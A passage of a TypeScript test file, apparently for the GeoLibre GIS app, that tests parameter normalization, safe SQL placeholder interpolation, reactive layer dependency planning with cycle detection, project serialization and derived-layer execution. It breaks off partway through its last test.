import assert from "node:assert/strict";
import { describe, it } from "node:test";
import type { FeatureCollection, Polygon } from "geojson";
import {
  applyProjectToStore,
  buildReactiveDependencyGraph,
  clearHistory,
  computeDerivationFingerprint,
  createEmptyProject,
  DEFAULT_LAYER_STYLE,
  extractDerivationDependencies,
  extractSqlParameterIds,
  getEffectiveLayerDerivation,
  hasDisallowedAutomaticSqlAccess,
  interpolateSqlParameters,
  isValidAppParameterId,
  normalizeAppParameters,
  normalizeLayerDerivation,
  parseProject,
  planReactiveRecompute,
  projectFromStore,
  resetAppParametersToDefaults,
  resolveToolParametersWithBindings,
  serializeProject,
  setHistoryCoalesceMs,
  undo,
  useAppStore,
  type AppParameter,
  type GeoLibreLayer,
  type ProcessingModel,
} from "@geolibre/core";
import { VECTOR_TOOLS } from "@geolibre/processing";
import {
  executeDerivedLayer,
  executeReactivePlan,
} from "../apps/geolibre-desktop/src/lib/reactive-executor";
import {
  clearReactiveStatuses,
  findReactiveDependentLayers,
  getReactiveLayerStatus,
  subscribeReactiveStatus,
} from "../apps/geolibre-desktop/src/lib/reactive-layers";
import {
  refreshSqlQueryLayer,
  sqlQueryLayerMetadata,
} from "../apps/geolibre-desktop/src/lib/sql-query-layer";

const SAMPLE_AOI: Polygon = {
  type: "Polygon",
  coordinates: [
    [
      [-74.5, 40.3],
      [-73.5, 40.3],
      [-73.5, 41.1],
      [-74.5, 41.1],
      [-74.5, 40.3],
    ],
  ],
};

function makeLayer(
  id: string,
  name: string,
  geojson: FeatureCollection,
  extra?: Partial<GeoLibreLayer>,
): GeoLibreLayer {
  return {
    id,
    name,
    type: "geojson",
    source: { type: "geojson" },
    visible: true,
    opacity: 1,
    style: { ...DEFAULT_LAYER_STYLE },
    metadata: {},
    geojson,
    ...extra,
  };
}

describe("Pillar 2: AppParameter and LayerDerivation normalization", () => {
  it("validates and normalizes all five AppParameter control types", () => {
    assert.equal(isValidAppParameterId("buffer_km"), true);
    assert.equal(isValidAppParameterId("123bad"), false);
    assert.equal(isValidAppParameterId("has space"), false);

    const normalized = normalizeAppParameters([
      {
        id: "buffer_km",
        label: "Buffer Radius",
        type: "number",
        min: 1,
        max: 50,
        step: 1,
        unit: "km",
        value: 999, // clamped to max
        defaultValue: 10,
      },
      {
        id: "buffer_km", // duplicate id dropped
        label: "Duplicate",
        type: "number",
        min: 0,
        max: 10,
        value: 5,
        defaultValue: 5,
      },
      {
        id: "category",
        label: "Category",
        type: "select",
        options: ["airport", { value: "heliport", label: "Heliport" }],
        value: "heliport",
        defaultValue: "airport",
      },
      {
        id: "dissolve",
        label: "Dissolve Buffers",
        type: "boolean",
        value: true,
        defaultValue: false,
      },
      {
        id: "window",
        label: "Date Window",
        type: "date-range",
        value: ["2025-01-01", "2025-06-30"],
        defaultValue: ["2024-01-01", "2024-12-31"],
      },
      {
        id: "study_area",
        label: "Study Area",
        type: "aoi",
        value: SAMPLE_AOI,
        defaultValue: null,
      },
      { id: "bad_select", label: "Empty", type: "select", options: [] },
      {
        id: "bad_aoi",
        label: "Bad AOI",
        type: "aoi",
        value: { type: "Point", coordinates: [0, 0] },
        defaultValue: null,
      },
    ]);

    assert.ok(normalized);
    assert.equal(normalized.length, 6);
    assert.equal(normalized[0].type, "number");
    assert.equal(normalized[0].value, 50);
    assert.equal(normalized[1].value, "heliport");
    assert.equal(normalized[2].value, true);
    assert.deepEqual(normalized[3].value, ["2025-01-01", "2025-06-30"]);
    assert.deepEqual(normalized[4].value, SAMPLE_AOI);
    // Invalid AOI geometry falls back to null defaultValue
    assert.equal(normalized[5].id, "bad_aoi");
    assert.equal(normalized[5].value, null);

    const reset = resetAppParametersToDefaults(normalized);
    assert.equal(reset[0].value, 10);
    assert.equal(reset[1].value, "airport");
    assert.equal(reset[2].value, false);
    assert.deepEqual(reset[3].value, ["2024-01-01", "2024-12-31"]);
    assert.equal(reset[4].value, null);
  });

  it("validates vector-tool, sql-query, and model-graph derivations", () => {
    const vt = normalizeLayerDerivation({
      kind: "vector-tool",
      toolId: "buffer",
      parameters: { layer: "src-1", distance: 10 },
      parameterBindings: { distance: "buffer_km" },
    });
    assert.deepEqual(vt, {
      kind: "vector-tool",
      toolId: "buffer",
      parameters: { layer: "src-1", distance: 10 },
      parameterBindings: { distance: "buffer_km" },
      autoUpdate: true,
    });

    const sql = normalizeLayerDerivation({
      kind: "sql-query",
      engine: "duckdb",
      sql: "SELECT * FROM airports WHERE elev > {{min_elev}}",
      parameterIds: ["min_elev"],
      autoUpdate: false,
    });
    assert.deepEqual(sql, {
      kind: "sql-query",
      engine: "duckdb",
      sql: "SELECT * FROM airports WHERE elev > {{min_elev}}",
      parameterIds: ["min_elev"],
      autoUpdate: false,
    });

    const mg = normalizeLayerDerivation({
      kind: "model-graph",
      modelId: "model-1",
      outputNodeId: "out-1",
      parameterBindings: { "node-1.distance": "buffer_km" },
    });
    assert.equal(mg?.kind, "model-graph");

    assert.equal(normalizeLayerDerivation({ kind: "unknown" }), null);
    assert.equal(
      normalizeLayerDerivation({ kind: "sql-query", engine: "postgres", sql: "SELECT 1" }),
      null,
    );
  });
});

describe("Pillar 2: SQL parameter interpolation and tool parameter binding", () => {
  const params: AppParameter[] = [
    {
      id: "min_pop",
      label: "Min Pop",
      type: "number",
      min: 0,
      max: 1000,
      value: 250,
      defaultValue: 100,
    },
    {
      id: "city",
      label: "City",
      type: "select",
      options: [{ value: "O'Hare" }],
      value: "O'Hare",
      defaultValue: "O'Hare",
    },
    { id: "only_open", label: "Open", type: "boolean", value: true, defaultValue: false },
    {
      id: "dates",
      label: "Dates",
      type: "date-range",
      value: ["2025-01-01", "2025-03-31"],
      defaultValue: ["2025-01-01", "2025-03-31"],
    },
    { id: "aoi", label: "AOI", type: "aoi", value: SAMPLE_AOI, defaultValue: null },
  ];
  const paramsById = new Map(params.map((p) => [p.id, p] as const));

  it("extracts placeholders and safely interpolates SQL literals", () => {
    const template =
      "SELECT * FROM sites WHERE pop >= {{min_pop}} AND name = {{city}} AND active = {{only_open}} " +
      "AND dt BETWEEN {{dates.start}} AND {{dates.end}} AND ST_Intersects(geom, {{aoi}}) AND extra = {{unknown}} AND literal = '{{city}}'";
    assert.deepEqual(extractSqlParameterIds(template), [
      "min_pop",
      "city",
      "only_open",
      "dates",
      "aoi",
      "unknown",
    ]);

    const interpolated = interpolateSqlParameters(template, paramsById);
    assert.ok(interpolated.includes("pop >= 250"));
    assert.ok(interpolated.includes("name = 'O''Hare'"));
    assert.ok(interpolated.includes("active = TRUE"));
    assert.ok(interpolated.includes("BETWEEN '2025-01-01' AND '2025-03-31'"));
    assert.ok(interpolated.includes('ST_GeomFromGeoJSON(\'{"type":"Polygon"'));
    assert.ok(interpolated.includes("extra = {{unknown}}"));
    assert.ok(interpolated.includes("literal = '{{city}}'"));
  });

  it("resolves tool bindings and wraps AOI polygons into synthetic overlay layers", () => {
    const resolved = resolveToolParametersWithBindings(
      {
        kind: "vector-tool",
        toolId: "clip",
        parameters: { layer: "src-1", distance: 5 },
        parameterBindings: { distance: "min_pop", overlay: "aoi" },
      },
      paramsById,
    );
    assert.equal(resolved.parameters.distance, 250);
    assert.equal(resolved.syntheticLayers.length, 1);
    assert.equal(resolved.parameters.overlay, resolved.syntheticLayers[0].id);
    assert.deepEqual(resolved.syntheticLayers[0].geojson.features[0].geometry, SAMPLE_AOI);
  });
});

describe("Pillar 2: Reactive dependency graph, topological planning, and fingerprinting", () => {
  const emptyFc: FeatureCollection = { type: "FeatureCollection", features: [] };

  it("plans only the affected downstream subgraph in topological order and detects cycles", () => {
    const layerA = makeLayer("A", "Airports", emptyFc);
    const layerB = makeLayer("B", "Buffered Airports", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "A", distance: 10 },
        parameterBindings: { distance: "radius_km" },
      },
    });
    const layerC = makeLayer("C", "Buffer Centroids", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "centroid",
        parameters: { layer: "B" },
      },
    });
    const layerUnrelated = makeLayer("U", "Unrelated", emptyFc);
    const layerSql = makeLayer("S", "Filtered SQL", emptyFc, {
      metadata: {
        sourceKind: "sql-query",
        sqlQuery: {
          engine: "duckdb",
          sql: "SELECT * FROM airports WHERE elev > {{min_elev}}",
        },
      },
    });

    const params: AppParameter[] = [
      {
        id: "radius_km",
        label: "Radius",
        type: "number",
        min: 1,
        max: 100,
        value: 10,
        defaultValue: 10,
      },
      {
        id: "min_elev",
        label: "Min Elev",
        type: "number",
        min: 0,
        max: 5000,
        value: 100,
        defaultValue: 100,
      },
    ];

    const layers = [layerA, layerB, layerC, layerUnrelated, layerSql];
    const graph = buildReactiveDependencyGraph(layers, params);

    // Changing radius_km affects only B -> C (not S or U)
    const paramPlan = planReactiveRecompute(graph, [], ["radius_km"]);
    assert.deepEqual(paramPlan.orderedLayerIds, ["B", "C"]);
    assert.deepEqual(paramPlan.cycleLayerIds, []);

    // Changing layer A affects B, C, and S (with B strictly before C)
    const layerPlan = planReactiveRecompute(graph, ["A"], []);
    assert.ok(layerPlan.orderedLayerIds.indexOf("B") < layerPlan.orderedLayerIds.indexOf("C"));
    assert.ok(layerPlan.orderedLayerIds.includes("S"));
    assert.equal(layerPlan.orderedLayerIds.includes("U"), false);

    // Cycle safety: X <-> Y must not infinite-loop
    const cycleX = makeLayer("X", "Cycle X", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "Y", distance: 1 },
      },
    });
    const cycleY = makeLayer("Y", "Cycle Y", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "X", distance: 1 },
      },
    });
    const cycleGraph = buildReactiveDependencyGraph([cycleX, cycleY]);
    const cyclePlan = planReactiveRecompute(cycleGraph, ["X"], []);
    assert.deepEqual(cyclePlan.orderedLayerIds, []);
    assert.deepEqual(cyclePlan.cycleLayerIds.sort(), ["X", "Y"]);
  });

  it("knows the layer inputs of every vector tool without loading the tools", () => {
    // The shell builds the graph with core's own list of layer parameters, so
    // that the first view does not need the tool registry (issue #4110).
    for (const tool of VECTOR_TOOLS) {
      const inputs = tool.parameters.map(({ id }) => makeLayer(`in-${id}`, id, emptyFc));
      const derived = makeLayer("derived", tool.name, emptyFc, {
        derivation: {
          kind: "vector-tool",
          toolId: tool.id,
          parameters: Object.fromEntries(
            tool.parameters.map(({ id, type }) => [
              id,
              type === "layers" ? [`in-${id}`] : `in-${id}`,
            ]),
          ),
        },
      });
      assert.deepEqual(
        extractDerivationDependencies(derived, [...inputs, derived]).upstreamLayerIds.toSorted(),
        tool.parameters
          .filter(({ type }) => type === "layer" || type === "layers")
          .map(({ id }) => `in-${id}`)
          .toSorted(),
        tool.id,
      );
    }
  });

  it("produces stable fingerprints for unrelated changes and new ones when inputs change", () => {
    const fc1: FeatureCollection = {
      type: "FeatureCollection",
      features: [
        { type: "Feature", properties: { a: 1 }, geometry: { type: "Point", coordinates: [0, 0] } },
      ],
    };
    const fc2: FeatureCollection = {
      type: "FeatureCollection",
      features: [
        { type: "Feature", properties: { a: 2 }, geometry: { type: "Point", coordinates: [1, 1] } },
      ],
    };
    const src = makeLayer("src", "Source", fc1);
    const derived = makeLayer("drv", "Derived", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "src", distance: 5 },
        parameterBindings: { distance: "r" },
      },
    });
    const p1: AppParameter = {
      id: "r",
      label: "R",
      type: "number",
      min: 1,
      max: 50,
      value: 5,
      defaultValue: 5,
    };
    const p2: AppParameter = { ...p1, value: 20 };

    const deps = extractDerivationDependencies(derived, [src, derived]);
    const fpA = computeDerivationFingerprint(
      derived,
      deps,
      new Map([
        ["src", src],
        ["drv", derived],
      ]),
      new Map([["r", p1]]),
    );
    // Changing style/opacity on src does not change fingerprint
    const srcRestyled = { ...src, opacity: 0.5 };
    const fpRestyled = computeDerivationFingerprint(
      derived,
      deps,
      new Map([
        ["src", srcRestyled],
        ["drv", derived],
      ]),
      new Map([["r", p1]]),
    );
    assert.equal(fpA, fpRestyled);

    // Changing parameter value changes fingerprint
    const fpParam = computeDerivationFingerprint(
      derived,
      deps,
      new Map([
        ["src", src],
        ["drv", derived],
      ]),
      new Map([["r", p2]]),
    );
    assert.notEqual(fpA, fpParam);

    // Changing upstream geojson changes fingerprint
    const srcEdited = { ...src, geojson: fc2 };
    const fpData = computeDerivationFingerprint(
      derived,
      deps,
      new Map([
        ["src", srcEdited],
        ["drv", derived],
      ]),
      new Map([["r", p1]]),
    );
    assert.notEqual(fpA, fpData);
  });
});

describe("Pillar 2: Project persistence and Zustand store actions", () => {
  it("round-trips appParameters and layer.derivation through .geolibre.json and supports undo", () => {
    setHistoryCoalesceMs(0);
    const store = useAppStore.getState();
    store.newProject({ name: "Reactive App" });
    clearHistory();

    const baseFc: FeatureCollection = {
      type: "FeatureCollection",
      features: [
        {
          type: "Feature",
          properties: { name: "JFK" },
          geometry: { type: "Point", coordinates: [-73.78, 40.64] },
        },
      ],
    };
    const srcId = store.addGeoJsonLayer("Airports", baseFc);
    store.addAppParameter({
      id: "radius_km",
      label: "Buffer Radius",
      type: "number",
      min: 1,
      max: 100,
      step: 1,
      unit: "km",
      value: 15,
      defaultValue: 10,
    });
    const drvId = store.addGeoJsonLayer("Airport Buffers", baseFc, undefined, null, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: srcId, distance: 10, units: "kilometers" },
        parameterBindings: { distance: "radius_km" },
        autoUpdate: true,
      },
    });

    // Update parameter value and verify undo restores it
    store.setAppParameterValue("radius_km", 40);
    assert.equal(useAppStore.getState().appParameters[0].value, 40);
    undo();
    assert.equal(useAppStore.getState().appParameters[0].value, 15);

    // Serialize -> parse -> hydrate round-trip
    const snapshot = projectFromStore(useAppStore.getState());
    const json = serializeProject(snapshot);
    const reparsed = parseProject(json);
    assert.ok(reparsed.appParameters);
    assert.equal(reparsed.appParameters.length, 1);
    assert.equal(reparsed.appParameters[0].id, "radius_km");
    const reparsedDrv = reparsed.layers.find((l) => l.id === drvId);
    assert.equal(reparsedDrv?.derivation?.kind, "vector-tool");

    const applied = applyProjectToStore(reparsed);
    assert.equal(applied.appParameters.length, 1);
    assert.equal(applied.appParameters[0].value, 15);

    // Empty project omits appParameters for backward compatibility
    const empty = createEmptyProject();
    assert.equal(empty.appParameters, undefined);
  });
});

describe("Pillar 2: Reactive executor (multi-hop vector tools, AOI, SQL, model-graph, cancellation)", () => {
  const pointsFc: FeatureCollection = {
    type: "FeatureCollection",
    features: [
      {
        type: "Feature",
        properties: { name: "NYC", pop: 800 },
        geometry: { type: "Point", coordinates: [-73.98, 40.75] },
      },
      {
        type: "Feature",
        properties: { name: "LA", pop: 400 },
        geometry: { type: "Point", coordinates: [-118.24, 34.05] },
      },
    ],
  };

  it("executes a multi-hop reactive chain (buffer -> centroid) with parameter slider updates", async () => {
    clearReactiveStatuses();
    let statusChanges = 0;
    const unsubscribe = subscribeReactiveStatus(() => {
      statusChanges++;
    });

    const src = makeLayer("src", "Cities", pointsFc);
    const buffered = makeLayer(
      "buf",
      "City Buffers",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "vector-tool",
          toolId: "buffer",
          parameters: { layer: "src", distance: 10, units: "kilometers" },
          parameterBindings: { distance: "radius_km" },
        },
      },
    );
    const centroids = makeLayer(
      "cen",
      "Buffer Centroids",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "vector-tool",
          toolId: "centroids",
          parameters: { layer: "buf" },
        },
      },
    );

    const paramSmall: AppParameter = {
      id: "radius_km",
      label: "Radius",
      type: "number",
      min: 1,
      max: 100,
      value: 10,
      defaultValue: 10,
    };
    const paramLarge: AppParameter = { ...paramSmall, value: 50 };

    const layers = [src, buffered, centroids];
    const graph = buildReactiveDependencyGraph(layers, [paramSmall]);
    const plan = planReactiveRecompute(graph, [], ["radius_km"]);
    assert.deepEqual(plan.orderedLayerIds, ["buf", "cen"]);

    const run1 = await executeReactivePlan(plan, { layers, appParameters: [paramSmall] });
    assert.equal(run1.errors.length, 0);
    assert.equal(run1.updated.length, 2);
    assert.equal(run1.updated[0].layerId, "buf");
    assert.equal(run1.updated[0].geojson.features.length, 2);
    assert.equal(run1.updated[1].layerId, "cen");
    assert.equal(run1.updated[1].geojson.features.length, 2);

    const ringSmall = (run1.updated[0].geojson.features[0].geometry as Polygon).coordinates[0];
    const smallSpan =
      Math.max(...ringSmall.map((c) => c[0])) - Math.min(...ringSmall.map((c) => c[0]));

    const run2 = await executeReactivePlan(plan, { layers, appParameters: [paramLarge] });
    const ringLarge = (run2.updated[0].geojson.features[0].geometry as Polygon).coordinates[0];
    const largeSpan =
      Math.max(...ringLarge.map((c) => c[0])) - Math.min(...ringLarge.map((c) => c[0]));
    assert.ok(
      largeSpan > smallSpan * 4,
      `expected 50km buffer span (${largeSpan}) >> 10km (${smallSpan})`,
    );

    assert.equal(getReactiveLayerStatus("buf")?.status, "idle");
    assert.ok(statusChanges >= 4);
    unsubscribe();
    clearReactiveStatuses();
  });

  it("lists the live layers computed directly or transitively from a layer", () => {
    const empty: FeatureCollection = { type: "FeatureCollection", features: [] };
    const derive = (id: string, name: string, toolId: string, input: string) =>
      makeLayer(id, name, empty, {
        derivation: { kind: "vector-tool", toolId, parameters: { layer: input } },
      });
    const src = makeLayer("src", "Cities", pointsFc);
    const other = makeLayer("other", "Rivers", pointsFc);
    const buf = derive("buf", "City Buffers", "buffer", "src");
    const cen = derive("cen", "Buffer Centroids", "centroids", "buf");
    const riverCen = derive("rcen", "River Centroids", "centroids", "other");
    const layers = [cen, riverCen, buf, other, src];

    const names = (id: string) => findReactiveDependentLayers(id, layers).map((l) => l.name);
    // Project order, and the branch built on "Rivers" is not affected.
    assert.deepEqual(names("src"), ["Buffer Centroids", "City Buffers"]);
    assert.deepEqual(names("buf"), ["Buffer Centroids"]);
    assert.deepEqual(names("cen"), []);
    assert.deepEqual(names("other"), ["River Centroids"]);
  });

  it("errors instead of publishing an empty result when a vector-tool input layer was removed", async () => {
    clearReactiveStatuses();
    const filtered = makeLayer(
      "big",
      "Big Cities",
      { type: "FeatureCollection", features: [pointsFc.features[0]] },
      {
        derivation: {
          kind: "vector-tool",
          toolId: "select-by-value",
          parameters: { layer: "src", field: "pop", operator: "gte", value: "500" },
          parameterBindings: { value: "min_pop" },
        },
      },
    );
    const minPop: AppParameter = {
      id: "min_pop",
      label: "Min population",
      type: "number",
      min: 0,
      max: 1000,
      value: 300,
      defaultValue: 500,
    };

    // The source layer "src" has been deleted; only the derived layer remains.
    const layers = [filtered];
    await assert.rejects(
      () => executeDerivedLayer(filtered, { layers, appParameters: [minPop] }),
      (err: unknown) => err instanceof Error && /no longer in the project/.test(err.message),
    );

    const plan = planReactiveRecompute(
      buildReactiveDependencyGraph(layers, [minPop]),
      [],
      ["min_pop"],
    );
    assert.deepEqual(plan.orderedLayerIds, ["big"]);
    const run = await executeReactivePlan(plan, { layers, appParameters: [minPop] });
    assert.equal(run.updated.length, 0, "an empty result must not replace the last good one");
    assert.equal(run.errors.length, 1);
    const status = getReactiveLayerStatus("big");
    assert.equal(status?.status, "error");
    assert.equal(status?.errorKey, "appControls.errors.missingInputLayer");
    assert.deepEqual(status?.errorParams, { layer: "Big Cities" });
    clearReactiveStatuses();
  });

  it("handles AOI pass-through when unset and executes parameterized SQL and model-graph derivations", async () => {
    const src = makeLayer("src", "Cities", pointsFc);

    // AOI pass-through when value is null
    const clipped = makeLayer(
      "clipped",
      "Clipped",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "vector-tool",
          toolId: "clip",
          parameters: { layer: "src" },
          parameterBindings: { overlay: "aoi" },
        },
      },
    );
    const unsetAoi: AppParameter = {
      id: "aoi",
      label: "AOI",
      type: "aoi",
      value: null,
      defaultValue: null,
    };
    const passThrough = await executeDerivedLayer(clipped, {
      layers: [src, clipped],
      appParameters: [unsetAoi],
    });
    assert.equal(passThrough.features.length, 2);

    // SQL query derivation with interpolated parameter
    let executedSql = "";
    const sqlLayer = makeLayer(
      "sql",
      "Big Cities",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "sql-query",
          engine: "duckdb",
          sql: "SELECT * FROM cities WHERE pop >= {{min_pop}}",
          parameterIds: ["min_pop"],
        },
      },
    );
    const minPop: AppParameter = {
      id: "min_pop",
      label: "Min Pop",
      type: "number",
      min: 0,
      max: 1000,
      value: 500,
      defaultValue: 500,
    };
    const sqlOut = await executeDerivedLayer(sqlLayer, {
      layers: [src, sqlLayer],
      appParameters: [minPop],
      runSql: async (sql) => {
        executedSql = sql;
        return { geojson: { type: "FeatureCollection", features: [pointsFc.features[0]] } };
      },
    });
    assert.equal(executedSql, "SELECT * FROM cities WHERE pop >= 500");
    assert.equal(sqlOut.features.length, 1);

    // Model-graph derivation with parameter binding override
    const model: ProcessingModel = {
      id: "m1",
      name: "Buffer Pipeline",
      steps: [],
      graph: {
        nodes: [
          { id: "in1", kind: "input", x: 0, y: 0, layerId: "src" },
          {
            id: "t1",
            kind: "tool",
            x: 200,
            y: 0,
            provider: "vector",
            toolId: "buffer",
            parameters: { distance: 5, units: "kilometers" },
          },
          { id: "out1", kind: "output", x: 400, y: 0, name: "Buffered" },
        ],
        edges: [
          { id: "e1", from: "in1", fromPort: "out", to: "t1", toPort: "layer" },
          { id: "e2", from: "t1", fromPort: "out", to: "out1", toPort: "in" },
        ],
      },
    };
    const modelLayer = makeLayer(
      "ml",
      "Model Out",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "model-graph",
          modelId: "m1",
          outputNodeId: "out1",
          parameterBindings: { "t1.distance": "radius_km" },
        },
      },
    );
    const radiusParam: AppParameter = {
      id: "radius_km",
      label: "Radius",
      type: "number",
      min: 1,
      max: 100,
      value: 25,
      defaultValue: 10,
    };
    const modelOut = await executeDerivedLayer(modelLayer, {
      layers: [src, modelLayer],
      appParameters: [radiusParam],
      models: [model],
    });
    assert.equal(modelOut.features.length, 2);
    assert.equal(modelOut.features[0].geometry?.type, "Polygon");

    // Cancellation stops execution cleanly
    const controller = new AbortController();
    controller.abort();
    const cancelled = await executeReactivePlan(
      { orderedLayerIds: ["ml"], cycleLayerIds: [] },
      {
        layers: [src, modelLayer],
        appParameters: [radiusParam],
        models: [model],
        signal: controller.signal,
      },
    );
    assert.equal(cancelled.cancelled, true);
    assert.equal(cancelled.updated.length, 0);
  });

  it("coerces bound parameter values to match tool parameter types (e.g. number slider -> select-by-value string)", async () => {
    const airports = makeLayer("airports", "Airports", {
      type: "FeatureCollection",
      features: [
        {
          type: "Feature",
          properties: { iata: "DEN", elevation_ft: 5431 },
          geometry: { type: "Point", coordinates: [-104.67, 39.86] },
        },
        {
          type: "Feature",
          properties: { iata: "JFK", elevation_ft: 13 },
          geometry: { type: "Point", coordinates: [-73.78, 40.64] },
        },
        {
          type: "Feature",
          properties: { iata: "ABQ", elevation_ft: 5355 },
          geometry: { type: "Point", coordinates: [-106.61, 35.04] },
        },
      ],
    });
    const filtered = makeLayer(
      "filtered",
      "High Elevation Airports",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "vector-tool",
          toolId: "select-by-value",
          parameters: {
            layer: "airports",
            field: "elevation_ft",
            operator: "gte",
            value: "0",
          },
          parameterBindings: { value: "min_elev" },
          autoUpdate: true,
        },
      },
    );
    const minElev: AppParameter = {
      id: "min_elev",
      label: "Min Elevation",
      type: "number",
      min: 0,
      max: 6000,
      value: 4000,
      defaultValue: 0,
    };

    // select-by-value expects string `value`, while `min_elev` is a number slider.
    const result = await executeDerivedLayer(filtered, {
      layers: [airports, filtered],
      appParameters: [minElev],
    });
    assert.equal(result.features.length, 2);
    assert.deepEqual(
      result.features.map((f) => f.properties?.iata),
      ["DEN", "ABQ"],
    );

    // Also verify string -> number and string -> boolean coercion in resolveToolParametersWithBindings.
    const numSelect: AppParameter = {
      id: "radius_choice",
      label: "Radius Choice",
      type: "select",
      options: [{ value: "25" }, { value: "50" }],
      value: "50",
      defaultValue: "25",
    };
    const boolSelect: AppParameter = {
      id: "flag_choice",
      label: "Flag Choice",
      type: "select",
      options: [{ value: "true" }, { value: "false" }],
      value: "true",
      defaultValue: "false",
    };
    const resolved = resolveToolParametersWithBindings(
      {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "airports" },
        parameterBindings: { distance: "radius_choice", dissolve: "flag_choice" },
      },
      new Map<string, AppParameter>([
        ["radius_choice", numSelect],
        ["flag_choice", boolSelect],
      ]),
      undefined,
      [
        { id: "distance", type: "number" },
        { id: "dissolve", type: "boolean" },
      ],
    );
    assert.strictEqual(resolved.parameters.distance, 50);
    assert.strictEqual(resolved.parameters.dissolve, true);
  });

  it("handles negative SQL numbers, quoted SQL placeholders, SQL relation positions, self-cycles, cycle blocking, and nested model inputs", () => {
    // 1. Negative numbers parenthesized; quoted strings and comments untouched
    const params = new Map<string, AppParameter>([
      [
        "offset",
        {
          id: "offset",
          label: "Offset",
          type: "number",
          min: -100,
          max: 100,
          value: -5,
          defaultValue: 0,
        },
      ],
      [
        "mode",
        {
          id: "mode",
          label: "Mode",
          type: "select",
          options: [{ value: "large" }],
          value: "large",
          defaultValue: "large",
        },
      ],
    ]);
    const interpolated = interpolateSqlParameters(
      "SELECT x-{{offset}}, '{{mode}}' AS literal, {{mode}} AS bound -- {{offset}}\nFROM airports",
      params,
    );
    assert.equal(
      interpolated,
      "SELECT x-(-5), '{{mode}}' AS literal, 'large' AS bound -- {{offset}}\nFROM airports",
    );
    assert.deepEqual(
      extractSqlParameterIds("SELECT '{{mode}}', {{offset}} /* {{ignored}} */ FROM airports"),
      ["offset"],
    );

    // 2. SQL dependency extraction matches relation positions only (not column names)
    const emptyFc: FeatureCollection = { type: "FeatureCollection", features: [] };
    const airports = makeLayer("l_airports", "Airports", emptyFc);
    const distance = makeLayer("l_distance", "Distance", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "l_buffers", distance: 10 },
      },
    });
    const buffers = makeLayer("l_buffers", "Buffers", emptyFc, {
      derivation: {
        kind: "sql-query",
        engine: "duckdb",
        sql: "SELECT * FROM airports WHERE distance < {{radius}}",
      },
    });
    const sqlDeps = extractDerivationDependencies(buffers, [airports, distance, buffers]);
    assert.deepEqual(sqlDeps.upstreamLayerIds, ["l_airports"]);

    // 3. Self-referencing vector derivation is detected as a cycle
    const selfRef = makeLayer("l_self", "Self", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "l_self", distance: 5 },
        parameterBindings: { distance: "r" },
      },
    });
    const selfGraph = buildReactiveDependencyGraph([selfRef], [{ id: "r" }]);
    const selfPlan = planReactiveRecompute(selfGraph, [], ["r"]);
    assert.deepEqual(selfPlan.orderedLayerIds, []);
    assert.deepEqual(selfPlan.cycleLayerIds, ["l_self"]);
    assert.deepEqual(selfPlan.blockedByCycleLayerIds, []);

    // 4. Cycle members vs. downstream layers blocked by an upstream cycle
    const cycA = makeLayer("cycA", "Cycle A", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "cycB", distance: 1 },
      },
    });
    const cycB = makeLayer("cycB", "Cycle B", emptyFc, {
      derivation: {
        kind: "vector-tool",
        toolId: "buffer",
        parameters: { layer: "cycA", distance: 1 },
      },
    });
    const downC = makeLayer("downC", "Downstream C", emptyFc, {
      derivation: { kind: "vector-tool", toolId: "centroids", parameters: { layer: "cycB" } },
    });
    const cycGraph = buildReactiveDependencyGraph([cycA, cycB, downC]);
    const cycPlan = planReactiveRecompute(cycGraph, ["cycA"]);
    assert.deepEqual(cycPlan.orderedLayerIds, []);
    assert.deepEqual(cycPlan.cycleLayerIds.slice().sort(), ["cycA", "cycB"]);
    assert.deepEqual(cycPlan.blockedByCycleLayerIds, ["downC"]);

    // 5. Nested model-graph input nodes register upstream layer dependencies
    const nestedSrc = makeLayer("l_nested_src", "Nested Source", emptyFc);
    const nestedModel: ProcessingModel = {
      id: "m_nested",
      name: "Nested Model",
      steps: [],
      graph: {
        nodes: [
          {
            id: "loop1",
            kind: "iterate-features",
            x: 0,
            y: 0,
            body: {
              nodes: [{ id: "inner_in", kind: "input", x: 0, y: 0, layerId: "l_nested_src" }],
              edges: [],
            },
          },
        ],
        edges: [],
      },
    };
    const modelDerived = makeLayer("l_model", "Model Out", emptyFc, {
      derivation: { kind: "model-graph", modelId: "m_nested", outputNodeId: "out1" },
    });
    const nestedDeps = extractDerivationDependencies(
      modelDerived,
      [nestedSrc, modelDerived],
      [nestedModel],
    );
    assert.deepEqual(nestedDeps.upstreamLayerIds, ["l_nested_src"]);

    // 6. Reversed date-range pairs normalize into chronological order
    const normalizedDates = normalizeAppParameters([
      {
        id: "window",
        label: "Window",
        type: "date-range",
        value: ["2025-12-31", "2024-01-01"],
        defaultValue: ["2025-12-31", "2024-01-01"],
      },
    ]);
    assert.ok(normalizedDates);
    assert.deepEqual(normalizedDates[0].value, ["2024-01-01", "2025-12-31"]);
  });

  it("blocks downstream layers on upstream failure, keeps independent branches running, and handles model output IDs/errors", async () => {
    const src = makeLayer("src", "Source", {
      type: "FeatureCollection",
      features: [
        {
          type: "Feature",
          properties: { name: "A" },
          geometry: { type: "Point", coordinates: [-105, 40] },
        },
      ],
    });
    const prevDownstreamFc: FeatureCollection = {
      type: "FeatureCollection",
      features: [
        {
          type: "Feature",
          properties: { preserved: true },
          geometry: { type: "Point", coordinates: [0, 0] },
        },
      ],
    };
    const failingA = makeLayer(
      "failA",
      "Failing A",
      { type: "FeatureCollection", features: [] },
      {
        derivation: {
          kind: "vector-tool",
